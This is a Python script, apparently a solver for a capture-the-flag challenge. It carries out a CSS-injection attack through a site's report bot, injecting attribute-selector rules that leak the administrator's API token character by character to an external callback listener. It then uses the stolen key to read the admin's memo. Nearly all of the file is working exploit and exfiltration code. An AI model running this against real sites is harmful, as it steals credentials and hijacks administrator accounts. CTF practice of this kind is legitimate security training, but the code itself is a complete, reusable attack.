#!/usr/bin/env python3
"""CSS Injection CTF solver for the provided challenge source (no writeup used).

Usage:
  python css_injection_live_solver.py --target http://CHALLENGE:PORT \
    --callback https://YOUR-PUBLIC-HTTPS-HOST --listen-port 9000

A public ingress/tunnel must forward /hit?guess=... to this listener.
This script does not obtain a real FLAG without a running challenge instance.
"""
import argparse
import queue
import string
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlencode, urlsplit, parse_qs
import requests

GIF = bytes.fromhex('47494638396101000100800000000000ffffff21f90401000000002c00000000010001000002024401003b')


def run(args):
    hits = queue.Queue()

    class Receiver(BaseHTTPRequestHandler):
        def do_GET(self):
            parts = urlsplit(self.path)
            guesses = parse_qs(parts.query).get('guess', []) if parts.path == '/hit' else []
            for guess in guesses:
                hits.put(guess)
                print('[+] image request:', guess, flush=True)
            self.send_response(200 if guesses else 404)
            self.send_header('Content-Type', 'image/gif')
            self.send_header('Content-Length', str(len(GIF)))
            self.end_headers()
            self.wfile.write(GIF)

        def log_message(self, *a):
            pass

    server = ThreadingHTTPServer((args.listen_host, args.listen_port), Receiver)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print('[*] Listening:', args.listen_host, args.listen_port)
    print('[*] Callback externally available as:', args.callback.rstrip('/') + '/hit')
    base = args.target.rstrip('/')
    callback = args.callback.rstrip('/')
    http = requests.Session()
    token = ''
    try:
        for index in range(8):
            while not hits.empty():
                hits.get_nowait()
            rules = []
            for char in string.ascii_lowercase:
                guess = token + char
                selector = f'#InputApitoken[value^="{guess}"]'
                image = f'{callback}/hit?' + urlencode({'guess': guess})
                rules.append(selector + '{background-image:url("' + image + '")!important}')
            injection = 'white;}' + ''.join(rules)
            report_path = '/mypage?' + urlencode({'color': injection})
            response = http.post(base + '/report', data={'path': report_path}, timeout=args.timeout)
            print(f'[*] Round {index + 1}: report HTTP {response.status_code}')
            if response.status_code >= 400:
                raise RuntimeError('Report returned an HTTP error')
            try:
                candidates = set()
                first = hits.get(timeout=args.timeout)
                candidates.add(first)
                # Drain immediately queued hits (multiple matches signal a problem).
                while not hits.empty():
                    candidates.add(hits.get_nowait())
            except queue.Empty:
                raise RuntimeError('No CSS callback reached the listener. Check publicly reachable callback URL, server/bot and filtering.')
            candidates = {x for x in candidates if len(x) == index + 1 and x.startswith(token)}
            if len(candidates) != 1:
                raise RuntimeError(f'Expected a unique matching prefix, received {candidates}')
            token = next(iter(candidates))
            print(f'[+] recovered prefix {index + 1}/8: {token}', flush=True)

        response = http.get(base + '/api/me', headers={'API-KEY': token}, timeout=args.timeout)
        print('[*] /api/me:', response.status_code, response.text[:800])
        payload = response.json()
        if payload.get('username') != 'administrator':
            raise RuntimeError('Recovered key did not authenticate as administrator')
        response = http.get(base + '/api/memo', headers={'API-KEY': token}, timeout=args.timeout)
        print('[+] /api/memo:', response.status_code, response.text)
    finally:
        server.shutdown()


if __name__ == '__main__':
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument('--target', required=True, help='Running challenge origin, e.g. http://example:8000')
    p.add_argument('--callback', required=True, help='Public URL mapping to this HTTP listener, e.g. https://abc.trycloudflare.com')
    p.add_argument('--listen-host', default='0.0.0.0')
    p.add_argument('--listen-port', type=int, default=9000)
    p.add_argument('--timeout', type=float, default=20)
    run(p.parse_args())
